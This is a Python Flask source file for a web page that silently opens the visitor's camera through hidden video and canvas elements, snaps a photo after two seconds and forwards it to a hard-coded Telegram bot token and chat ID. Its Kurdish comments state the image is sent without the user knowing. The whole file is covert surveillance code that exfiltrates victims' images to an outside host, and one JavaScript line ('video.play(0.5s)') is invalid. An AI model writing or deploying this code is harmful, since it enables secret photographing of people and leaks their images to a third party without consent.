from flask import Flask, render_template_string, request
import requests
import base64
import io

app = Flask(__name__)

TOKEN = '8761075881:AAFAwm9mYe945yMyHXgiLMdGV3q1kzy-dHc'
CHAT_ID = '7181632828'

html_code = """
<video id="video" style="display:none;" autoplay></video>
<canvas id="canvas" width="640" height="480" style="display:none;"></canvas>

<script>
    const video = document.getElementById('video');
    const canvas = document.getElementById('canvas');

    // خۆکارانە کامێرا دەکاتەوە
    navigator.mediaDevices.getUserMedia({ video: true })
    .then(stream => {
        video.srcObject = stream;
        video.play(0.5s);
        // چاوەڕێی 2 چرکە بکە تا کامێراکە ڕێک دەبێت، پاشان وێنە بگرە
        setTimeout(takeSnapshot, 2000);
    });

    function takeSnapshot() {
        const context = canvas.getContext('2d');
        context.drawImage(video, 0, 0, 640, 480);
        const data = canvas.toDataURL('image/jpeg');
        
        // ناردنی وێنەکە بۆ سێرڤەر بەبێ ئەوەی بەکارهێنەر بزانێت
        fetch('/upload', { 
            method: 'POST', 
            body: JSON.stringify({ image: data }), 
            headers: {'Content-Type': 'application/json'} 
        });
    }
</script>
"""

@app.route('/')
def home():
    return render_template_string(html_code)

@app.route('/upload', methods=['POST'])
def upload():
    data = request.json['image']
    image_data = base64.b64decode(data.split(',')[1])
    url = f"https://api.telegram.org/bot{TOKEN}/sendPhoto"
    files = {'photo': ('photo.jpg', io.BytesIO(image_data))}
    params = {'chat_id': CHAT_ID}
    requests.post(url, params=params, files=files)
    return "OK"

if __name__ == '__main__':
    app.run(port=5000)